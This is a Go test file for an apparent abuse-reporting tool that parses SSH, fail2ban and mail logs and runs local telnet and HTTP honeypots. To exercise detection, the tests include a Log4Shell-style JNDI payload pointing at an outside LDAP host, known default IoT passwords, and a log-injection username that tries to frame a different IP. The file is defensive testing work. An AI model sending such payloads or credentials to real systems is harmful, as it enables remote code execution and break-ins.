package sources

import (
	"context"
	"fmt"
	"io"
	"log/slog"
	"net"
	"strconv"
	"strings"
	"testing"
	"time"

	"github.com/moyaicloud/sneechbot/internal/config"
	"github.com/moyaicloud/sneechbot/internal/event"
)

func sshCfg() *config.SSH {
	c := config.Default().Sources.SSH
	return &c
}

func TestParseSSHLine(t *testing.T) {
	cfg := sshCfg()
	tests := []struct {
		name string
		line string
		ok   bool
		ip   string
		kind string
		user string
	}{
		{"classic invalid user", "Dec  3 14:02:11 web1 sshd[812]: Invalid user admin from 45.135.232.10 port 51234",
			true, "45.135.232.10", event.KindInvalidUser, "admin"},
		{"rfc3339 prefix + sshd-session", "2026-12-03T14:02:11.123456+00:00 web1 sshd-session[9001]: Invalid user oracle from 2001:4860:4860::8888 port 40022",
			true, "2001:4860:4860::8888", event.KindInvalidUser, "oracle"},
		{"failed password valid user", "Dec  3 14:02:12 web1 sshd[812]: Failed password for root from 45.135.232.10 port 51234 ssh2",
			true, "45.135.232.10", event.KindAuthFail, ""},
		{"failed password invalid user is a duplicate", "Dec  3 14:02:12 web1 sshd[812]: Failed password for invalid user admin from 45.135.232.10 port 51234 ssh2",
			false, "", "", ""},
		{"authenticating user closed", "Dec  3 14:02:13 web1 sshd[812]: Connection closed by authenticating user root 45.135.232.10 port 51234 [preauth]",
			true, "45.135.232.10", event.KindAuthFail, ""},
		{"disconnected invalid user is a duplicate", "Dec  3 14:02:13 web1 sshd[812]: Disconnected from invalid user admin 45.135.232.10 port 51234 [preauth]",
			false, "", "", ""},
		{"max auth attempts", "Dec  3 14:02:14 web1 sshd[812]: error: maximum authentication attempts exceeded for root from 45.135.232.10 port 51234 ssh2 [preauth]",
			true, "45.135.232.10", event.KindAuthFail, ""},
		{"scanner no ident", "Dec  3 14:02:15 web1 sshd[813]: Did not receive identification string from 80.94.95.11 port 61000",
			true, "80.94.95.11", event.KindScan, ""},
		{"scanner banner", "Dec  3 14:02:15 web1 sshd[813]: banner exchange: Connection from 80.94.95.11 port 61000: invalid format",
			true, "80.94.95.11", event.KindScan, ""},
		{"scanner kex", "Dec  3 14:02:15 web1 sshd[813]: Unable to negotiate with 80.94.95.11 port 61000: no matching key exchange method found.",
			true, "80.94.95.11", event.KindScan, ""},
		{"ipv4-mapped", "Dec  3 14:02:15 web1 sshd[813]: Did not receive identification string from ::ffff:80.94.95.11 port 61000",
			true, "80.94.95.11", event.KindScan, ""},
		{"accepted login is a trusted login", "Dec  3 14:02:16 web1 sshd[814]: Accepted publickey for deploy from 198.51.100.4 port 50000 ssh2: ED25519 SHA256:abc",
			true, "198.51.100.4", event.KindLoginOK, ""},
		{"accepted password", "Dec  3 14:02:16 web1 sshd-session[814]: Accepted password for root from 2001:db8::5 port 50000 ssh2",
			true, "2001:db8::5", event.KindLoginOK, ""},
		{"other process ignored", "Dec  3 14:02:16 web1 CRON[1]: Invalid user admin from 45.135.232.10 port 1",
			false, "", "", ""},
		{"empty username", "Dec  3 14:02:11 web1 sshd[812]: Invalid user  from 45.135.232.10 port 51234",
			true, "45.135.232.10", event.KindInvalidUser, ""},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			ev, ok := ParseSSHLine(tt.line, cfg)
			if ok != tt.ok {
				t.Fatalf("ok = %v, want %v (%+v)", ok, tt.ok, ev)
			}
			if !ok {
				return
			}
			if ev.IP.String() != tt.ip || ev.Kind != tt.kind || ev.Username != tt.user {
				t.Fatalf("got ip=%s kind=%s user=%q, want ip=%s kind=%s user=%q", ev.IP, ev.Kind, ev.Username, tt.ip, tt.kind, tt.user)
			}
			// Logins are never counted, so they carry no categories.
			if ev.Source != event.SourceSSH || (len(ev.Categories) == 0) != (ev.Kind == event.KindLoginOK) {
				t.Fatalf("bad source/categories: %+v", ev)
			}
		})
	}
}

// An attacker chooses the username; it must never decide which IP is blamed.
func TestParseSSHUsernameInjection(t *testing.T) {
	cfg := sshCfg()
	lines := []string{
		"Dec  3 14:02:11 web1 sshd[812]: Invalid user x from 9.9.9.9 port 1 from 45.135.232.10 port 51234",
		"Dec  3 14:02:11 web1 sshd[812]: error: maximum authentication attempts exceeded for invalid user x from 9.9.9.9 port 1 from 45.135.232.10 port 51234 ssh2 [preauth]",
	}
	for _, l := range lines {
		ev, ok := ParseSSHLine(l, cfg)
		if !ok {
			t.Fatalf("not parsed: %s", l)
		}
		if ev.IP.String() != "45.135.232.10" {
			t.Fatalf("blamed %s for %q", ev.IP, l)
		}
	}
}

func TestParseSSHUsernamesNone(t *testing.T) {
	cfg := sshCfg()
	cfg.IncludeUsernames = "none"
	ev, ok := ParseSSHLine("Dec  3 14:02:11 web1 sshd[812]: Invalid user admin from 45.135.232.10 port 51234", cfg)
	if !ok || ev.Username != "" {
		t.Fatalf("username kept with include_usernames=none: %+v", ev)
	}
}

func TestParseSSHJournaldMessage(t *testing.T) {
	ev, ok := ParseSSHMessage("Invalid user test from 45.135.232.10 port 3333", sshCfg())
	if !ok || ev.Username != "test" {
		t.Fatalf("journald message not parsed: %+v %v", ev, ok)
	}
}

func TestParseFail2ban(t *testing.T) {
	cfg := config.Default().Sources.Fail2ban
	cfg.IgnoreJails = []string{"test-*"}
	tests := []struct {
		line string
		ok   bool
		jail string
		cats []int
	}{
		{"2026-12-03 14:06:23,123 fail2ban.actions        [812]: NOTICE  [sshd] Ban 45.135.232.10", true, "sshd", []int{18, 22}},
		{"2026-12-03 14:06:23,123 fail2ban.actions        [812]: NOTICE  [nginx-limit-req] Ban 45.135.232.10", true, "nginx-limit-req", []int{21}},
		{"2026-12-03 14:06:23,123 fail2ban.actions        [812]: NOTICE  [nginx-http-auth] Ban 45.135.232.10", true, "nginx-http-auth", []int{18, 21}},
		{"2026-12-03 14:06:23,123 fail2ban.actions        [812]: NOTICE  [custom] Ban 2a01:4f8::1", true, "custom", []int{15}},
		{"2026-12-03 14:06:23,123 fail2ban.actions        [812]: NOTICE  [sshd] Restore Ban 45.135.232.10", false, "", nil},
		{"2026-12-03 14:06:23,123 fail2ban.actions        [812]: NOTICE  [sshd] Unban 45.135.232.10", false, "", nil},
		{"2026-12-03 14:06:23,123 fail2ban.filter         [812]: INFO    [sshd] Found 45.135.232.10 - 2026-12-03 14:06:22", false, "", nil},
		{"2026-12-03 14:06:23,123 fail2ban.actions        [812]: NOTICE  [test-jail] Ban 45.135.232.10", false, "", nil},
	}
	for _, tt := range tests {
		ev, ok := ParseFail2banLine(tt.line, &cfg)
		if ok != tt.ok {
			t.Fatalf("%q: ok = %v", tt.line, ok)
		}
		if !ok {
			continue
		}
		if ev.Detail != tt.jail || !equalInts(ev.Categories, tt.cats) {
			t.Fatalf("%q: jail=%q cats=%v, want %q %v", tt.line, ev.Detail, ev.Categories, tt.jail, tt.cats)
		}
	}
}

// Bans from jails that read firewall logs or guard UDP services are not
// based on completed TCP connections, which is all AbuseIPDB accepts.
func TestFail2banJailsWithoutConnections(t *testing.T) {
	cfg := config.Default().Sources.Fail2ban
	ban := func(jail string) string {
		return "2026-12-03 14:06:23,123 fail2ban.actions        [812]: NOTICE  [" + jail + "] Ban 45.135.232.10"
	}
	for _, jail := range []string{"ufw", "UFW-block", "iptables-portscan", "portscan", "named-refused", "asterisk", "psad"} {
		if ev, ok := ParseFail2banLine(ban(jail), &cfg); ok {
			t.Errorf("jail %s: ban counted: %+v", jail, ev)
		}
	}
	for _, jail := range []string{"sshd", "nginx-http-auth", "recidive", "dovecot", "custom"} {
		if _, ok := ParseFail2banLine(ban(jail), &cfg); !ok {
			t.Errorf("jail %s: ban not counted", jail)
		}
	}
	// Listing the jail in jails: says that its service uses TCP.
	cfg.Jails["asterisk"] = []int{18}
	if ev, ok := ParseFail2banLine(ban("asterisk"), &cfg); !ok || !equalInts(ev.Categories, []int{18}) {
		t.Errorf("listed jail not counted: %v %+v", ok, ev)
	}
}

func equalInts(a, b []int) bool {
	if len(a) != len(b) {
		return false
	}
	for i := range a {
		if a[i] != b[i] {
			return false
		}
	}
	return true
}

func TestSanitizeText(t *testing.T) {
	got := SanitizeText("root\r\nxc3511\x00\xff\\", 100)
	want := `root\r\nxc3511\x00\xff\\`
	if got != want {
		t.Fatalf("got %q, want %q", got, want)
	}
	if got := SanitizeText(strings.Repeat("a", 50), 10); got != "aaaaaaaaaa…" {
		t.Fatalf("truncation: %q", got)
	}
}

func freePort(t *testing.T) int {
	t.Helper()
	ln, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	defer ln.Close()
	return ln.Addr().(*net.TCPAddr).Port
}

func TestHoneypot(t *testing.T) {
	port := freePort(t)
	cfg := config.Default().Sources.Honeypot
	cfg.Listen = "127.0.0.1"
	cfg.ReadTimeout = config.Duration(300 * time.Millisecond)
	cfg.Ports = []config.HoneypotPort{{Port: port, Name: "telnet", Banner: "login: ", Prompts: []string{"Password: "}, Categories: []int{14, 23}}}
	out := make(chan event.Event, 4)
	h := &Honeypot{Cfg: &cfg, Out: out, Health: event.NewHealth(),
		Logger: slog.New(slog.NewTextHandler(io.Discard, nil)), Now: time.Now}
	ctx, cancel := context.WithCancel(context.Background())
	done := make(chan struct{})
	go func() { _ = h.Run(ctx); close(done) }()
	defer func() { cancel(); <-done }()
	// As if the firewall source had seen this port blocked; a connection
	// that gets through must clear it.
	defer func() {
		for _, st := range h.Health.Snapshot() {
			if st.Name == PortHealthName(port) && !st.OK {
				t.Errorf("port still flagged after a connection got through: %+v", st)
			}
		}
	}()

	var conn net.Conn
	var err error
	for i := 0; i < 50; i++ {
		if conn, err = net.Dial("tcp", "127.0.0.1:"+strconv.Itoa(port)); err == nil {
			break
		}
		time.Sleep(20 * time.Millisecond)
	}
	if err != nil {
		t.Fatal(err)
	}
	h.Health.Set(PortHealthName(port), false, "the firewall blocks this port")
	buf := make([]byte, 64)
	n, _ := conn.Read(buf)
	if string(buf[:n]) != "login: " {
		t.Fatalf("banner = %q", buf[:n])
	}
	_, _ = conn.Write([]byte("root\r\n"))
	n, _ = conn.Read(buf)
	if string(buf[:n]) != "Password: " {
		t.Fatalf("prompt = %q", buf[:n])
	}
	_, _ = conn.Write([]byte("xc3511\r\n"))

	select {
	case ev := <-out:
		if ev.Port != port || ev.Kind != event.KindLogin || ev.IP.String() != "127.0.0.1" {
			t.Fatalf("bad event %+v", ev)
		}
		if fmt.Sprint(ev.Categories) != "[14 18 23]" {
			t.Fatalf("categories = %v, want Brute-Force added", ev.Categories)
		}
		if ev.Detail != `root\r\nxc3511\r\n` {
			t.Fatalf("payload = %q", ev.Detail)
		}
	case <-time.After(3 * time.Second):
		t.Fatal("no honeypot event")
	}
	conn.Close()
	st := h.Health.Snapshot()
	if len(st) == 0 {
		t.Fatal("no health recorded")
	}
}

func TestHoneypotPortInUse(t *testing.T) {
	ln, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	defer ln.Close()
	port := ln.Addr().(*net.TCPAddr).Port
	cfg := config.Default().Sources.Honeypot
	cfg.Listen = "127.0.0.1"
	cfg.Ports = []config.HoneypotPort{{Port: port, Categories: []int{14}}}
	health := event.NewHealth()
	h := &Honeypot{Cfg: &cfg, Out: make(chan event.Event, 1), Health: health,
		Logger: slog.New(slog.NewTextHandler(io.Discard, nil)), Now: time.Now}
	ctx, cancel := context.WithCancel(context.Background())
	go func() { time.Sleep(100 * time.Millisecond); cancel() }()
	_ = h.Run(ctx)
	for _, s := range health.Snapshot() {
		if s.Name == PortHealthName(port) && !s.OK {
			return
		}
	}
	t.Fatalf("busy port not reported as unhealthy: %+v", health.Snapshot())
}

func TestClassifyPayload(t *testing.T) {
	telnet := config.HoneypotPort{Port: 2323, Prompts: []string{"Password: "}, Categories: []int{14, 23}}
	adb := config.HoneypotPort{Port: 5555, Categories: []int{14, 23}}
	for _, tc := range []struct {
		name    string
		port    config.HoneypotPort
		payload string
		want    string
	}{
		{"nothing sent", telnet, "", event.KindConnect},
		{"username and password", telnet, "root\r\nxc3511\r\n", event.KindLogin},
		{"blank password", telnet, "admin\r\n\r\n", event.KindLogin},
		{"bare newlines", telnet, "root\nvizxv\n", event.KindLogin},
		{"NUL after CR", telnet, "root\r\x00admin\r\x00", event.KindLogin},
		{"after telnet negotiation", telnet, "\xff\xfd\x01\xff\xfb\x1f\xff\xfa\x1f\x00\x50\x00\x18\xff\xf0root\r\n1234\r\n", event.KindLogin},
		{"negotiation only", telnet, "\xff\xfd\x01\xff\xfb\x03", event.KindProbe},
		{"username only, then gone", telnet, "root\r\n", event.KindProbe},
		{"no newline", telnet, "root", event.KindProbe},
		{"empty lines", telnet, "\r\n\r\n\r\n", event.KindProbe},
		{"HTTP request", telnet, "GET / HTTP/1.1\r\nHost: x\r\n\r\n", event.KindProbe},
		{"SSH client", telnet, "SSH-2.0-Go\r\nxx\r\n", event.KindProbe},
		{"Redis command", telnet, "*1\r\n$4\r\nPING\r\n", event.KindProbe},
		{"TLS hello", telnet, "\x16\x03\x01\x02\x00\x01\x00\x01\xfc\x03\x03\r\n\r\n", event.KindProbe},
		{"login text on a port without prompts", adb, "root\r\nxc3511\r\n", event.KindProbe},
		{"data on a port without prompts", adb, "CNXN\x00\x00\x00\x01", event.KindProbe},
	} {
		if got := ClassifyPayload(tc.port, []byte(tc.payload)); got != tc.want {
			t.Errorf("%s: ClassifyPayload(%q) = %s, want %s", tc.name, tc.payload, got, tc.want)
		}
	}
}

func TestHoneypotCategories(t *testing.T) {
	p := config.HoneypotPort{Port: 2323, Categories: []int{14, 23}}
	if got := fmt.Sprint(HoneypotCategories(p, event.KindLogin)); got != "[14 18 23]" {
		t.Errorf("login categories = %s", got)
	}
	if got := fmt.Sprint(HoneypotCategories(p, event.KindProbe)); got != "[14 23]" {
		t.Errorf("probe categories = %s", got)
	}
	if fmt.Sprint(p.Categories) != "[14 23]" {
		t.Errorf("port config modified: %v", p.Categories)
	}
}

func TestLoginEventIsNeverCounted(t *testing.T) {
	ev, ok := ParseSSHLine("Dec  3 14:02:16 web1 sshd[814]: Accepted publickey for deploy from 198.51.100.4 port 50000 ssh2", sshCfg())
	if !ok || ev.Rule != "" || len(ev.Categories) != 0 || ev.Username != "" {
		t.Fatalf("login event = %+v", ev)
	}
}

// Only a login with something an attacker can guess counts as a password login.
func TestLoginByPassword(t *testing.T) {
	for method, want := range map[string]bool{
		"password": true, "keyboard-interactive/pam": true,
		"publickey": false, "hostbased": false, "gssapi-with-mic": false,
	} {
		ev, ok := ParseSSHMessage("Accepted "+method+" for deploy from 198.51.100.4 port 50000 ssh2", sshCfg())
		if !ok || ev.Kind != event.KindLoginOK || ev.ByPassword != want {
			t.Errorf("%s: ok=%v by password=%v, want %v", method, ok, ev.ByPassword, want)
		}
	}
	mailCfg := config.Default().Sources.Mail
	ev, ok := ParseMailLine("Dec  3 14:02:16 mx dovecot: imap-login: Login: user=<a@example.com>, method=PLAIN, rip=198.51.100.5, lip=203.0.113.5, TLS", &mailCfg)
	if !ok || !ev.ByPassword {
		t.Errorf("mail login: ok=%v %+v", ok, ev)
	}
}

func TestHTTPDecoy(t *testing.T) {
	port := freePort(t)
	cfg := config.Default().Sources.Honeypot
	cfg.Listen = "127.0.0.1"
	cfg.ReadTimeout = config.Duration(500 * time.Millisecond)
	cfg.Ports = []config.HoneypotPort{{Port: port, Name: "http", Protocol: "http", Categories: []int{14}}}
	out := make(chan event.Event, 8)
	h := &Honeypot{Cfg: &cfg, Out: out, Health: event.NewHealth(),
		Logger: slog.New(slog.NewTextHandler(io.Discard, nil)), Now: time.Now}
	ctx, cancel := context.WithCancel(context.Background())
	done := make(chan struct{})
	go func() { _ = h.Run(ctx); close(done) }()
	defer func() { cancel(); <-done }()

	send := func(payload string) (string, event.Event) {
		t.Helper()
		var conn net.Conn
		var err error
		for i := 0; i < 50; i++ {
			if conn, err = net.Dial("tcp", "127.0.0.1:"+strconv.Itoa(port)); err == nil {
				break
			}
			time.Sleep(20 * time.Millisecond)
		}
		if err != nil {
			t.Fatal(err)
		}
		defer conn.Close()
		if payload != "" {
			_, _ = conn.Write([]byte(payload))
		}
		_ = conn.SetReadDeadline(time.Now().Add(2 * time.Second))
		reply, _ := io.ReadAll(conn)
		select {
		case ev := <-out:
			return string(reply), ev
		case <-time.After(3 * time.Second):
			t.Fatal("no event")
		}
		return "", event.Event{}
	}

	reply, ev := send("GET /?x=${jndi:ldap://198.51.100.1/a} HTTP/1.1\r\nHost: x\r\nUser-Agent: Mozilla/5.0\r\n\r\n")
	if !strings.HasPrefix(reply, "HTTP/1.1 404 Not Found\r\n") || !strings.Contains(reply, "Server: nginx") {
		t.Fatalf("reply = %q", reply)
	}
	head, body, _ := strings.Cut(reply, "\r\n\r\n")
	if !strings.Contains(head, "Content-Length: "+strconv.Itoa(len(body))+"\r\n") {
		t.Fatalf("Content-Length does not match the body: %q", head)
	}
	if ev.Kind != event.KindExploit || fmt.Sprint(ev.Categories) != "[14 21]" ||
		ev.Detail != `GET /?x=${jndi:ldap://198.51.100.1/a} HTTP/1.1\nUser-Agent: Mozilla/5.0` {
		t.Fatalf("exploit event = %+v", ev)
	}
	if _, ev = send("GET / HTTP/1.1\r\nHost: x\r\n\r\n"); ev.Kind != event.KindProbe || fmt.Sprint(ev.Categories) != "[14]" {
		t.Fatalf("plain request = %+v", ev)
	}
	if reply, ev = send("\x16\x03\x01\x00\xa5\x01\x00\x00\xa1\x03\x03"); ev.Kind != event.KindProbe || reply != "" {
		t.Fatalf("TLS hello: reply %q, event %+v", reply, ev)
	}
	if _, ev = send(""); ev.Kind != event.KindConnect {
		t.Fatalf("silent connection = %+v", ev)
	}
}
